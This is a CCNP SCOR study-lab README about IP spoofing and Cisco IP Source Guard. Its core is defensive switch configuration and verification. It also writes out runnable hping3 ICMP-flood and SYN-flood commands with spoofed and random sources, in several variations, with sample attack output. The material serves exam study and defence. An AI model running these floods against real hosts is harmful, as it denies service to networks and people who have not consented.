# CCNP SCOR 350-701 - LAN Security: IP Spoofing & IP Source Guard

[![CCNP SCOR](https://img.shields.io/badge/CCNP-SCOR%20350--701-blue)](https://www.cisco.com/c/en/us/training-events/training-certifications/exams/current-list/scor-350-701.html)
[![License](https://img.shields.io/badge/License-Educational-green.svg)](LICENSE)
[![Lab Status](https://img.shields.io/badge/Lab-Verified-success.svg)](README.md)
[![Security](https://img.shields.io/badge/Topic-Layer%203%20Security-red.svg)](README.md)

> **Complete demonstration of IP Spoofing attacks (ICMP Flood & SYN Flood) and IP Source Guard implementation for CCNP Security SCOR 350-701 certification**

---

## 📋 Table of Contents

- [Overview](#overview)
- [Lab Topology](#lab-topology)
- [Understanding IP Spoofing](#understanding-ip-spoofing)
- [IP Spoofing Attacks](#ip-spoofing-attacks)
  - [ICMP Flood Attack (Ping DoS)](#icmp-flood-attack-ping-dos)
  - [SYN Flood Attack](#syn-flood-attack)
  - [Attack Execution with hping3](#attack-execution-with-hping3)
- [IP Source Guard (IPSG)](#ip-source-guard-ipsg)
  - [How IP Source Guard Works](#how-ip-source-guard-works)
  - [IPSG Configuration](#ipsg-configuration)
  - [Static IP Source Binding](#static-ip-source-binding)
- [Attack Demonstration](#attack-demonstration)
- [Mitigation and Verification](#mitigation-and-verification)
- [Complete Configuration Guide](#complete-configuration-guide)
- [CCNP SCOR Exam Topics](#ccnp-scor-exam-topics)
- [Troubleshooting](#troubleshooting)
- [Lab Requirements](#lab-requirements)
- [Additional Resources](#additional-resources)

---

## 🔍 Overview

This repository provides a comprehensive hands-on lab for understanding **IP Spoofing attacks** and implementing **IP Source Guard (IPSG)** as a Layer 2/3 security mechanism. These topics are essential for the **Cisco CCNP Security SCOR 350-701** certification exam.

### What You'll Learn

✅ **Understanding IP Spoofing** and its security implications  
✅ **ICMP Flood (Ping) DoS attacks** using hping3  
✅ **SYN Flood DoS attacks** using hping3  
✅ **IP Source Guard (IPSG)** configuration and implementation  
✅ **Integration with DHCP Snooping** for dynamic bindings  
✅ **Static IP Source Binding** for non-DHCP environments  
✅ **Attack mitigation** and verification techniques  
✅ **Layer 2/3 security** best practices  

### Attack Summary

| Attack Type | Tool | Target | Impact | Mitigation |
|-------------|------|--------|--------|------------|
| **ICMP Flood** | hping3 | 192.168.1.183 | DoS, resource exhaustion | IP Source Guard |
| **SYN Flood** | hping3 | 192.168.1.183:21 | TCP connection exhaustion | IP Source Guard + TCP SYN Cookies |
| **IP Spoofing** | hping3 | Any target | Identity masking, DDoS amplification | IP Source Guard |

### Defense Summary

| Defense Layer | Technology | Purpose | Effectiveness |
|---------------|------------|---------|---------------|
| **Layer 2** | IP Source Guard | Validates source IP at switch port | HIGH |
| **Layer 2** | DHCP Snooping | Creates IP-MAC binding database | HIGH |
| **Layer 3** | uRPF (Unicast Reverse Path Forwarding) | Router-level anti-spoofing | MEDIUM |
| **Layer 4** | TCP SYN Cookies | Prevents SYN flood state exhaustion | HIGH |

---

## 🌐 Lab Topology

![Network Topology](topology.png)

### Topology Overview

```
                    ┌─────────────────────┐
                    │   Router/Gateway    │
                    │   192.168.1.1/24    │
                    │   (Optional)        │
                    └──────────┬──────────┘
                               │ Gi0/24 (Trusted)
                               │
                    ┌──────────┴──────────┐
                    │   Cisco Switch      │
                    │   192.168.1.254/24  │
                    │  (IPSG Enabled)     │
                    └──────────┬──────────┘
                               │
           ┌───────────────────┼────────────────────┐
           │                   │                    │
      E0/1 (Untrusted)    E0/2 (Untrusted)    E0/3 (Untrusted)
      IPSG Enabled        IPSG Enabled        IPSG Enabled
           │                   │                    │
    ┌──────┴──────┐    ┌───────┴────────┐    ┌─────┴──────┐
    │  Attacker   │    │  Victim Server │    │   Client   │
    │ Kali Linux  │    │ 192.168.1.183  │    │  Devices   │
    │   (hping3)  │    │  (Web Server)  │    │   (DHCP)   │
    │ 192.168.1.50│    │   FTP on :21   │    │            │
    └─────────────┘    └────────────────┘    └────────────┘
```

### Network Details

| Device | Role | IP Address | MAC Address | Interface | IPSG Status |
|--------|------|------------|-------------|-----------|-------------|
| **Switch** | L2 Security Device | 192.168.1.254/24 | N/A | Management | N/A |
| **Attacker** | Kali Linux | 192.168.1.50/24 | AA:BB:CC:DD:EE:50 | E0/1 | UNTRUSTED |
| **Victim Server** | Ubuntu/Windows | 192.168.1.183/24 | 00:0C:29:XX:XX:83 | E0/2 | PROTECTED |
| **Legitimate Client** | Windows/Linux | DHCP | Various | E0/3 | PROTECTED |
| **Router (Optional)** | Gateway | 192.168.1.1/24 | 00:0C:29:XX:XX:01 | Gi0/24 | TRUSTED |

### VLAN Configuration

- **VLAN 1** - Default (All devices for this lab)
- **VLAN 10** - Production Data (alternative configuration)
- **VLAN 99** - Management (best practice)

### Port Assignment

- **E0/1** - Attacker machine (**UNTRUSTED**, IPSG enabled, will be blocked)
- **E0/2** - Victim server (**UNTRUSTED**, IPSG enabled, protected)
- **E0/3-E0/10** - Client devices (**UNTRUSTED**, IPSG enabled)
- **Gi0/24** - Uplink to router (**TRUSTED**, IPSG disabled)

---

## 🎯 Understanding IP Spoofing

### What is IP Spoofing?

**IP Spoofing** is a technique where an attacker creates IP packets with a forged (spoofed) source IP address to:
- **Hide their identity** and location
- **Impersonate** another device or trusted system
- **Bypass** IP-based access controls
- **Launch amplification attacks** (DDoS)
- **Evade detection** by security systems

### How IP Spoofing Works

```
┌────────────────────────────────────────────────────────────────┐
│              Normal vs Spoofed IP Packet                       │
└────────────────────────────────────────────────────────────────┘

NORMAL PACKET (Legitimate):
┌─────────────────────────────────────────────┐
│ Ethernet Header                             │
│  Src MAC: AA:BB:CC:DD:EE:50 (Attacker)     │
│  Dst MAC: 00:0C:29:XX:XX:83 (Victim)       │
├─────────────────────────────────────────────┤
│ IP Header                                   │
│  Src IP: 192.168.1.50 (Attacker - REAL)    │ ← Legitimate
│  Dst IP: 192.168.1.183 (Victim)            │
├─────────────────────────────────────────────┤
│ TCP/ICMP Header + Data                      │
└─────────────────────────────────────────────┘


SPOOFED PACKET (Malicious):
┌─────────────────────────────────────────────┐
│ Ethernet Header                             │
│  Src MAC: AA:BB:CC:DD:EE:50 (Attacker)     │
│  Dst MAC: 00:0C:29:XX:XX:83 (Victim)       │
├─────────────────────────────────────────────┤
│ IP Header                                   │
│  Src IP: 192.168.1.100 (SPOOFED!)          │ ← Forged IP!
│  Dst IP: 192.168.1.183 (Victim)            │
├─────────────────────────────────────────────┤
│ TCP/ICMP Header + Data                      │
└─────────────────────────────────────────────┘

Problem: Victim thinks packet is from 192.168.1.100
Reality: Packet actually from 192.168.1.50 (attacker)
```

### Why IP Spoofing is Dangerous

| Attack Scenario | How Spoofing Helps Attacker | Impact |
|----------------|----------------------------|--------|
| **DoS/DDoS** | Hide attack source, make blocking difficult | Service unavailability |
| **Amplification** | Use victim's IP as source in reflection attacks | Massive traffic amplification |
| **Identity Hiding** | Avoid IP-based logging and attribution | Untraceability |
| **Bypass ACLs** | Impersonate trusted IP addresses | Unauthorized access |
| **Frame Others** | Make attacks appear to come from innocent IPs | False attribution |

### IP Spoofing Attack Flow

```
Step 1: Attacker chooses victim IP to spoof
        ↓
Step 2: Attacker crafts packet with spoofed source IP
        ↓
Step 3: Packet sent to target (victim server)
        ↓
Step 4: Target receives packet, thinks it's from spoofed IP
        ↓
Step 5: Target may send response to spoofed IP (not attacker)
        ↓
Result: Attacker remains hidden, victim or 3rd party affected
```

---

## ⚠️ IP Spoofing Attacks

![Attack Demonstration](attack.png)

### Attack Types Demonstrated

This lab demonstrates two powerful DoS attacks using IP spoofing:

1. **ICMP Flood (Ping Flood)** - Overwhelm target with spoofed ICMP Echo requests
2. **SYN Flood** - Exhaust target's TCP connection table with spoofed SYN packets

Both attacks use **hping3**, a powerful packet crafting and network testing tool.

---

## 🔴 ICMP Flood Attack (Ping DoS)

### Attack Theory

**ICMP Flood** is a Denial of Service (DoS) attack where the attacker sends a massive number of ICMP Echo Request (ping) packets to overwhelm the target's network bandwidth and processing capacity.

### Attack Mechanism

```
┌────────────────────────────────────────────────────────────────┐
│                    ICMP Flood Attack Flow                      │
└────────────────────────────────────────────────────────────────┘

Attacker (192.168.1.50)
    │
    ├──► Generates thousands of ICMP Echo Requests/sec
    │    Source IP: 192.168.1.50 (SPOOFED as 192.168.1.50)
    │    Destination IP: 192.168.1.183 (Victim)
    │
    ├──► --flood flag = maximum speed (no wait between packets)
    │
    └────────────────────► Victim Server (192.168.1.183)
                                │
                                ├─► CPU overwhelmed processing ICMP
                                ├─► Network bandwidth saturated
                                ├─► Legitimate traffic dropped
                                └─► Service degraded or unavailable

Impact:
- High CPU utilization on victim
- Network congestion
- Legitimate services slow or unresponsive
- Possible system crash under sustained attack
```

### Attack Command - ICMP Flood

```bash
hping3 -1 --flood -a 192.168.1.50 192.168.1.183
```

**Command Breakdown:**

| Parameter | Value | Meaning |
|-----------|-------|---------|
| `hping3` | - | Packet crafting tool |
| `-1` | ICMP mode | Send ICMP Echo Request packets (ping) |
| `--flood` | Maximum speed | Send packets as fast as possible, no waiting |
| `-a 192.168.1.50` | Spoofed source IP | Fake the source IP (can be any IP) |
| `192.168.1.183` | Target IP | Victim server to attack |

### ICMP Flood Variations

```bash
# Basic ICMP flood with spoofed source
hping3 -1 --flood -a 192.168.1.50 192.168.1.183

# ICMP flood with specific packet count
hping3 -1 -c 10000 -a 192.168.1.50 192.168.1.183

# ICMP flood with custom data size (1000 bytes)
hping3 -1 --flood -d 1000 -a 192.168.1.50 192.168.1.183

# ICMP flood with random source IPs (harder to block)
hping3 -1 --flood --rand-source 192.168.1.183

# ICMP flood with verbose output
hping3 -1 --flood -a 192.168.1.50 -V 192.168.1.183
```

### Expected Attack Output

```bash
kali@kali:~$ sudo hping3 -1 --flood -a 192.168.1.50 192.168.1.183

HPING 192.168.1.183 (eth0 192.168.1.183): icmp mode set, 28 headers + 0 data bytes
hping in flood mode, no replies will be shown

[Press Ctrl+C to stop]

--- 192.168.1.183 hping statistic ---
2547896 packets transmitted, 0 packets received, 100% packet loss
round-trip min/avg/max = 0.0/0.0/0.0 ms
```

**What This Means:**
- **2,547,896 packets sent** in seconds
- **0 replies received** (flood mode doesn't wait for responses)
- **100% packet loss** (for the attacker, but victim receives all)

### Victim Impact

**On the victim server:**

```bash
# Monitor incoming ICMP traffic
sudo tcpdump -i eth0 icmp -n

# Output during attack:
# 14:23:45.123456 IP 192.168.1.50 > 192.168.1.183: ICMP echo request, id 0, seq 0, length 8
# 14:23:45.123458 IP 192.168.1.50 > 192.168.1.183: ICMP echo request, id 0, seq 1, length 8
# 14:23:45.123460 IP 192.168.1.50 > 192.168.1.183: ICMP echo request, id 0, seq 2, length 8
# (thousands per second...)

# Check system load
top
# CPU: 80-100% system time processing ICMP

# Check network statistics
netstat -s | grep -i icmp
# ICMP packets received: 2,547,896
```

---

## 🔴 SYN Flood Attack

### Attack Theory

**SYN Flood** is a sophisticated DoS attack that exploits the TCP three-way handshake by sending a massive number of TCP SYN packets with spoofed source IPs. The target allocates resources for each half-open connection, eventually exhausting its connection table.

### TCP Three-Way Handshake (Normal)

```
┌────────────────────────────────────────────────────────────────┐
│              Normal TCP Three-Way Handshake                    │
└────────────────────────────────────────────────────────────────┘

Client (192.168.1.50)                    Server (192.168.1.183)
    │                                            │
    ├──────► SYN (seq=100) ────────────────────►│
    │                                            ├─► Allocate resources
    │                                            │   (connection table entry)
    │                                            │
    │◄──────── SYN-ACK (seq=200, ack=101) ──────┤
    │                                            │
    ├──────► ACK (seq=101, ack=201) ───────────►│
    │                                            ├─► Connection ESTABLISHED
    │                                            │
    │◄─────────── Data Transfer ────────────────►│
```

### SYN Flood Attack Mechanism

```
┌────────────────────────────────────────────────────────────────┐
│                    SYN Flood Attack Flow                       │
└────────────────────────────────────────────────────────────────┘

Attacker (192.168.1.50)                  Victim Server (192.168.1.183:21)
    │                                            │
    ├──► SYN (src=192.168.1.50 SPOOFED) ───────►│
    │                                            ├─► Allocate resources
    │                                            │   Add to SYN queue
    │◄─ SYN-ACK sent to 192.168.1.50 (spoofed) ─┤
    │   (never reaches attacker)                 │   Wait for ACK...
    │                                            │   Timeout after 60s
    │                                            │
    ├──► SYN (src=192.168.1.100 SPOOFED) ──────►│
    │                                            ├─► Allocate more resources
    │◄─ SYN-ACK sent to 192.168.1.100 (spoofed)─┤
    │                                            │   Wait for ACK...
    │                                            │
    ├──► SYN (src=192.168.1.200 SPOOFED) ──────►│
    │                                            ├─► SYN queue filling up
    │◄─ SYN-ACK sent to 192.168.1.200 (spoofed)─┤
    │                                            │
    │   (Repeat thousands of times)              │
    │                                            │
                                                 ├─► SYN QUEUE FULL
                                                 ├─► Memory exhausted
                                                 └─► Legitimate SYNs dropped
                                                     SERVICE UNAVAILABLE
```

### Attack Command - SYN Flood

```bash
hping3 -V -c 1000 -d 100 -S -p 21 --flood -a 192.168.1.50 192.168.1.183
```

**Command Breakdown:**

| Parameter | Value | Meaning |
|-----------|-------|---------|
| `hping3` | - | Packet crafting tool |
| `-V` | Verbose | Show detailed output |
| `-c 1000` | Count 1000 | Send 1000 packets (can be higher or omitted for continuous) |
| `-d 100` | Data size | 100 bytes of data in each packet |
| `-S` | SYN flag | Set TCP SYN flag (initiate connection) |
| `-p 21` | Port 21 | Target port (FTP in this case) |
| `--flood` | Maximum speed | Send packets as fast as possible |
| `-a 192.168.1.50` | Spoofed source IP | Fake the source IP address |
| `192.168.1.183` | Target IP | Victim server |

### SYN Flood Variations

```bash
# Basic SYN flood to port 21 (FTP)
hping3 -V -c 1000 -d 100 -S -p 21 --flood -a 192.168.1.50 192.168.1.183

# SYN flood to port 80 (HTTP)
hping3 -S -p 80 --flood --rand-source 192.168.1.183

# SYN flood with specific source port
hping3 -S -p 443 -s 8080 --flood -a 192.168.1.50 192.168.1.183

# SYN flood with random source IPs (more effective)
hping3 -S -p 22 --flood --rand-source 192.168.1.183

# Continuous SYN flood (no count limit)
hping3 -S -p 80 --flood -a 192.168.1.50 192.168.1.183

# SYN flood with specific interface
hping3 -S -p 21 --flood -a 192.168.1.50 -I eth0 192.168.1.183

# SYN+ACK flood (different variant)
hping3 -SA -p 80 --flood -a 192.168.1.50 192.168.1.183
```

### Expected Attack Output

```bash
kali@kali:~$ sudo hping3 -V -c 1000 -d 100 -S -p 21 --flood -a 192.168.1.50 192.168.1.183

using eth0, addr: 192.168.1.50, MTU: 1500
HPING 192.168.1.183 (eth0 192.168.1.183): S set, 40 headers + 100 data bytes
hping in flood mode, no replies will be shown

len=46 ip=192.168.1.183 ttl=64 DF id=0 sport=21 flags=SA seq=0 win=5840 rtt=0.5 ms
len=46 ip=192.168.1.183 ttl=64 DF id=0 sport=21 flags=SA seq=1 win=5840 rtt=0.4 ms
len=46 ip=192.168.1.183 ttl=64 DF id=0 sport=21 flags=SA seq=2 win=5840 rtt=0.3 ms
[continues rapidly...]

[Press Ctrl+C to stop]

--- 192.168.1.183 hping statistic ---
1000 packets transmitted, 0 packets received, 100% packet loss
round-trip min/avg/max = 0.0/0.0/0.0 ms
```

**Key Observations:**
- **1000 SYN packets sent** in less than a second
- Server responds with **SYN-ACK** (flags=SA)
- Responses go to spoofed IP, not attacker
- Server waits for ACK that never comes

### Victim Impact

**On the victim server:**

```bash
# Monitor SYN packets
sudo tcpdump -i eth0 'tcp[tcpflags] & (tcp-syn) != 0' -n -c 20

# Output during attack:
# 14:30:12.456789 IP 192.168.1.50.12345 > 192.168.1.183.21: Flags [S], seq 1234567890
# 14:30:12.456790 IP 192.168.1.50.12346 > 192.168.1.183.21: Flags [S], seq 1234567891
# 14:30:12.456791 IP 192.168.1.50.12347 > 192.168.1.183.21: Flags [S], seq 1234567892
# (floods continuously...)

# Check TCP connection states
netstat -an | grep :21 | grep SYN_RECV | wc -l
# Output: 512 (or max queue size - all in SYN_RECV state!)

# Monitor system resources
ss -s
# TCP: 512 (estab 0, closed 0, orphaned 0, synrecv 512, timewait 0/0)

# Check for connection queue overflow
dmesg | grep -i "possible SYN flooding"
# Output: [12345.678] possible SYN flooding on port 21. Sending cookies.
```

---

## 🛡️ IP Source Guard (IPSG)

### What is IP Source Guard?

**IP Source Guard (IPSG)** is a Layer 2 security feature that prevents IP spoofing attacks by filtering traffic based on the **DHCP snooping binding database** or **static IP source bindings**. It validates that the source IP address in each packet matches the IP address assigned to that switch port.

### How IP Source Guard Works

```
┌────────────────────────────────────────────────────────────────┐
│              IP Source Guard Validation Process                │
└────────────────────────────────────────────────────────────────┘

Packet arrives on E0/1 (Untrusted Port with IPSG)
            │
            ├──► Extract Source IP and Port
            │    Src IP: 192.168.1.100
            │    Port: E0/1
            │
            ├──► Check IP Source Binding Table
            │         │
            │         ├─► Is there a binding for E0/1?
            │         │      │
            │         │      ├─► YES → Does IP match?
            │         │      │         │
            │         │      │         ├─► YES → FORWARD packet
            │         │      │         │
            │         │      │         └─► NO → DROP packet + LOG
            │         │      │
            │         │      └─► NO → DROP packet + LOG
            │
            └──► Logging and Statistics
                      │
                      ├─► Increment drop counter
                      ├─► Log violation (syslog)
                      └─► Alert administrator

Result: Only packets from authorized IPs on each port are forwarded
```

### IP Source Guard Trust Model

| Port Type | IPSG Status | Behavior |
|-----------|-------------|----------|
| **Uplinks to routers** | DISABLED | All traffic allowed (trusted) |
| **Trunk ports** | DISABLED | All traffic allowed (trusted) |
| **DHCP server ports** | DISABLED | All traffic allowed (trusted) |
| **Access ports (DHCP clients)** | ENABLED | IP validated against DHCP binding |
| **Access ports (static IP)** | ENABLED | IP validated against static binding |

### IP Source Guard Modes

IP Source Guard can operate in two modes:

| Mode | Configuration | What It Validates | Use Case |
|------|---------------|------------------|----------|
| **IP-only** | `ip verify source` | Source IP address only | Standard deployment |
| **IP+MAC** | `ip verify source port-security` | Source IP AND MAC address | Enhanced security with port security |

---

## 🔧 IP Source Guard Configuration

### Prerequisites

Before configuring IPSG, ensure:

```cisco
! 1. DHCP Snooping must be enabled (IPSG depends on it for dynamic bindings)
Switch# show ip dhcp snooping

! If not enabled:
Switch(config)# ip dhcp snooping
Switch(config)# ip dhcp snooping vlan 1

! 2. Trusted ports configured for DHCP
Switch(config)# interface gigabitethernet 0/24
Switch(config-if)# ip dhcp snooping trust
```

---

### Step-by-Step IPSG Configuration

#### **Step 1: Verify Current Configuration**

```cisco
! Check if IPSG is already configured
Switch# show ip verify source

! Check DHCP snooping status
Switch# show ip dhcp snooping

! Check current IP source bindings
Switch# show ip source binding
```

**Expected Output (before IPSG):**
```
IP source binding is not configured.
```

---

#### **Step 2: Enable IP Source Guard on Access Ports**

```cisco
! Enter global configuration
Switch# configure terminal

! Enable IPSG on specific interface (victim server port)
Switch(config)# interface ethernet 0/2
Switch(config-if)# description "Victim Server - IPSG Protected"
Switch(config-if)# ip verify source
Switch(config-if)# exit

! Enable on multiple interfaces (all access ports)
Switch(config)# interface range ethernet 0/1 - 10
Switch(config-if-range)# ip verify source
Switch(config-if-range)# exit

! Verify configuration
Switch# show ip verify source
```

**Expected Output:**
```
Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/1      ip           active       deny-all                            1
Et0/2      ip           active       deny-all                            1
Et0/3      ip           active       deny-all                            1
```

**Note:** At this point, IPSG is enabled but has no bindings, so it will **DROP ALL TRAFFIC** until bindings are configured.

---

#### **Step 3: Enable IP+MAC Verification (Optional - Enhanced Security)**

```cisco
! For even stricter security, verify both IP and MAC
! Requires port security to be enabled

! Enable port security first
Switch(config)# interface ethernet 0/2
Switch(config-if)# switchport port-security
Switch(config-if)# switchport port-security maximum 1
Switch(config-if)# switchport port-security mac-address sticky

! Enable IP+MAC verification
Switch(config-if)# ip verify source port-security
Switch(config-if)# exit

! Verify
Switch# show ip verify source
```

**Expected Output:**
```
Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/2      ip-mac       active       deny-all         deny-all           1
```

---

#### **Step 4: Configure Static IP Source Binding (for Non-DHCP Devices)**

For devices with **static IP addresses** (not using DHCP), you must manually create IP source bindings.

**Syntax:**
```cisco
ip source binding <MAC-address> vlan <vlan-id> <IP-address> interface <interface-id>
```

**Example - Add binding for victim server:**

```cisco
! Add static binding for victim server on E0/2
Switch(config)# ip source binding 000C.29XX.XX83 vlan 1 192.168.1.183 interface ethernet 0/2

! Add static binding for attacker (for testing)
Switch(config)# ip source binding AABB.CCDD.EE50 vlan 1 192.168.1.50 interface ethernet 0/1

! Verify bindings
Switch# show ip source binding
```

**Expected Output:**
```
MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
------------------  ---------------  ----------  -------------  ----  --------------------
000C.29XX.XX83      192.168.1.183    infinite    static         1     Ethernet0/2
AABB.CCDD.EE50      192.168.1.50     infinite    static         1     Ethernet0/1
Total number of bindings: 2
```

---

#### **Step 5: Configure Dynamic Bindings (DHCP Clients)**

For DHCP clients, bindings are created **automatically** from the DHCP snooping database:

```cisco
! Ensure DHCP snooping is operational
Switch# show ip dhcp snooping binding

! Example output:
MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
------------------  ---------------  ----------  -------------  ----  --------------------
0050.56XX.XX01      192.168.1.100    86340       dhcp-snooping  1     Ethernet0/3
0050.56XX.XX02      192.168.1.101    86298       dhcp-snooping  1     Ethernet0/4

! IPSG will automatically use these bindings
Switch# show ip source binding
```

**Expected Output:**
```
MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
------------------  ---------------  ----------  -------------  ----  --------------------
000C.29XX.XX83      192.168.1.183    infinite    static         1     Ethernet0/2
0050.56XX.XX01      192.168.1.100    86340       dhcp-snooping  1     Ethernet0/3
0050.56XX.XX02      192.168.1.101    86298       dhcp-snooping  1     Ethernet0/4
Total number of bindings: 3
```

---

#### **Step 6: Save Configuration**

```cisco
! Exit configuration mode
Switch(config)# exit

! Save configuration
Switch# copy running-config startup-config

! Or use shortcut
Switch# write memory
```

---

### Verification After Configuration

```cisco
! Verify IPSG is active
Switch# show ip verify source
```

**Expected Output (After Bindings):**
```
Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/1      ip           active       192.168.1.50                        1
Et0/2      ip           active       192.168.1.183                       1
Et0/3      ip           active       192.168.1.100                       1
```

```cisco
! Check specific interface
Switch# show ip verify source interface ethernet 0/2
```

**Expected Output:**
```
Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/2      ip           active       192.168.1.183    permit-all         1

IP Source Guard is configured on Ethernet0/2
```

---

## 🎯 Attack Demonstration

### Scenario: Attack WITHOUT IP Source Guard

**Initial State:**
- IPSG is **NOT** configured
- Attacker can spoof any IP address
- Victim is vulnerable

#### **Attack 1: ICMP Flood (No Protection)**

```bash
# On Kali Linux (Attacker)
kali@kali:~$ sudo hping3 -1 --flood -a 192.168.1.50 192.168.1.183

HPING 192.168.1.183 (eth0 192.168.1.183): icmp mode set, 28 headers + 0 data bytes
hping in flood mode, no replies will be shown

--- 192.168.1.183 hping statistic ---
5432198 packets transmitted
```

**Result:** ❌ **Attack succeeds** - Victim receives massive ICMP flood

---

#### **Attack 2: SYN Flood (No Protection)**

```bash
# On Kali Linux (Attacker)
kali@kali:~$ sudo hping3 -V -c 1000 -d 100 -S -p 21 --flood -a 192.168.1.50 192.168.1.183

using eth0, addr: 192.168.1.50, MTU: 1500
HPING 192.168.1.183 (eth0 192.168.1.183): S set, 40 headers + 100 data bytes

--- 192.168.1.183 hping statistic ---
1000 packets transmitted
```

**Result:** ❌ **Attack succeeds** - Victim's FTP service overwhelmed

---

### Scenario: Attack WITH IP Source Guard Enabled

**After Configuration:**
- IPSG is **ENABLED** on E0/1, E0/2
- Static binding: E0/1 → 192.168.1.50
- Static binding: E0/2 → 192.168.1.183
- Spoofed IPs will be **BLOCKED**

#### **Attack 1: ICMP Flood with Legitimate IP (Allowed)**

```bash
# Attack using attacker's real IP (192.168.1.50) - same as binding
kali@kali:~$ sudo hping3 -1 --flood -a 192.168.1.50 192.168.1.183
```

**Result:** ✅ **Attack allowed** (IP matches binding for E0/1)
- But this reveals attacker's real IP
- Can be blocked with ACLs or rate limiting

---

#### **Attack 2: ICMP Flood with Spoofed IP (Blocked)**

```bash
# Attack using spoofed IP (192.168.1.100) - does NOT match binding
kali@kali:~$ sudo hping3 -1 --flood -a 192.168.1.100 192.168.1.183
```

**Result:** 🛡️ **Attack BLOCKED by IPSG**

**On the switch:**
```cisco
Switch# show ip verify source interface ethernet 0/1

Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/1      ip           active       192.168.1.50     permit-all         1

! Check dropped packets
Switch# show interface ethernet 0/1 | include drops
  Input queue: 0/75/0/156789 (size/max/drops/flushes); Total output drops: 0
                                    ↑
                            IPSG dropped 156,789 packets!
```

---

#### **Attack 3: SYN Flood with Spoofed IP (Blocked)**

```bash
# SYN flood with random spoofed source IPs
kali@kali:~$ sudo hping3 -S -p 21 --flood --rand-source 192.168.1.183
```

**Result:** 🛡️ **Attack BLOCKED by IPSG**

**Verification:**
```cisco
Switch# show interface ethernet 0/1 statistics
! Look for high drop count

Switch# debug ip verify source packet
! Real-time debugging (use carefully)

IP source guard: Et0/1 packet dropped: src IP 192.168.1.123 not permitted
IP source guard: Et0/1 packet dropped: src IP 192.168.1.234 not permitted
IP source guard: Et0/1 packet dropped: src IP 192.168.1.45 not permitted
```

---

## ✅ Mitigation and Verification

![Verification Screenshot](verify.png)

### Complete Mitigation Strategy

```
┌────────────────────────────────────────────────────────────────┐
│         Defense in Depth Against IP Spoofing                   │
└────────────────────────────────────────────────────────────────┘

Layer 1: IP Source Guard (Primary Defense)
    ├─► Validates source IP at switch port
    ├─► Drops packets with non-matching IPs
    └─► Prevents spoofing at Layer 2

Layer 2: DHCP Snooping
    ├─► Creates IP-MAC binding database
    ├─► Provides bindings to IPSG
    └─► Prevents rogue DHCP servers

Layer 3: Rate Limiting
    ├─► Limits packets per second on ports
    ├─► Prevents flood attacks even with legitimate IPs
    └─► Reduces impact of allowed traffic floods

Layer 4: Access Control Lists (ACLs)
    ├─► Additional IP-based filtering
    ├─► Block specific source/destination combinations
    └─► Log suspicious traffic patterns

Layer 5: uRPF (Unicast Reverse Path Forwarding)
    ├─► Router-level anti-spoofing
    ├─► Verifies source IP reachability
    └─► Complements IPSG for inter-VLAN traffic
```

---

### Verification Commands

#### **1. Verify IP Source Guard Status**

```cisco
Switch# show ip verify source

Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/1      ip           active       192.168.1.50     permit-all         1
Et0/2      ip           active       192.168.1.183    permit-all         1
Et0/3      ip           active       192.168.1.100    permit-all         1
```

**Key Fields:**
- **Filter-type:** `ip` (IP-only) or `ip-mac` (IP+MAC)
- **Filter-mode:** `active` (enabled) or `inactive` (disabled)
- **IP-address:** Permitted source IP or `deny-all`
- **Mac-address:** Permitted MAC or `permit-all`

---

#### **2. Check IP Source Bindings**

```cisco
Switch# show ip source binding

MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
------------------  ---------------  ----------  -------------  ----  --------------------
000C.29XX.XX83      192.168.1.183    infinite    static         1     Ethernet0/2
AABB.CCDD.EE50      192.168.1.50     infinite    static         1     Ethernet0/1
0050.56XX.XX01      192.168.1.100    86234       dhcp-snooping  1     Ethernet0/3
Total number of bindings: 3
```

**Binding Types:**
- **static:** Manually configured (permanent)
- **dhcp-snooping:** Learned from DHCP (dynamic, expires)

---

#### **3. Verify Specific Interface**

```cisco
Switch# show ip verify source interface ethernet 0/2

Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/2      ip           active       192.168.1.183    permit-all         1
```

---

#### **4. Check for Dropped Packets**

```cisco
! Method 1: Interface statistics
Switch# show interface ethernet 0/1 | include drops
  Input queue: 0/75/0/234567 (size/max/drops/flushes)
                              ↑
                        IPSG drops

! Method 2: Detailed interface counters
Switch# show interface ethernet 0/1 counters errors

Port        Align-Err    FCS-Err   Xmit-Err    Rcv-Err  UnderSize OutDiscards
Et0/1               0          0          0     234567          0           0
                                                  ↑
                                          IPSG violations
```

---

#### **5. Monitor Real-Time Violations (Debug)**

```cisco
! Enable debugging (use with caution in production)
Switch# debug ip verify source packet

IP source guard: Et0/1 packet dropped: src IP 192.168.1.123 not permitted
IP source guard: Et0/1 packet dropped: src IP 10.0.0.1 not permitted
IP source guard: Et0/1 packet dropped: src IP 172.16.0.1 not permitted

! Disable debugging when done
Switch# no debug all
```

---

#### **6. Verify DHCP Snooping Integration**

```cisco
Switch# show ip dhcp snooping binding

MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
------------------  ---------------  ----------  -------------  ----  --------------------
0050.56XX.XX01      192.168.1.100    86234       dhcp-snooping  1     Ethernet0/3
0050.56XX.XX02      192.168.1.101    86156       dhcp-snooping  1     Ethernet0/4

! These bindings are automatically used by IPSG
```

---

### Testing IP Source Guard

#### **Test 1: Legitimate Traffic (Should Pass)**

```bash
# From attacker machine with legitimate IP
kali@kali:~$ ping -c 4 192.168.1.183

PING 192.168.1.183 (192.168.1.183) 56(84) bytes of data.
64 bytes from 192.168.1.183: icmp_seq=1 ttl=64 time=0.5 ms
64 bytes from 192.168.1.183: icmp_seq=2 ttl=64 time=0.4 ms
64 bytes from 192.168.1.183: icmp_seq=3 ttl=64 time=0.3 ms
64 bytes from 192.168.1.183: icmp_seq=4 ttl=64 time=0.4 ms

--- 192.168.1.183 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss
```

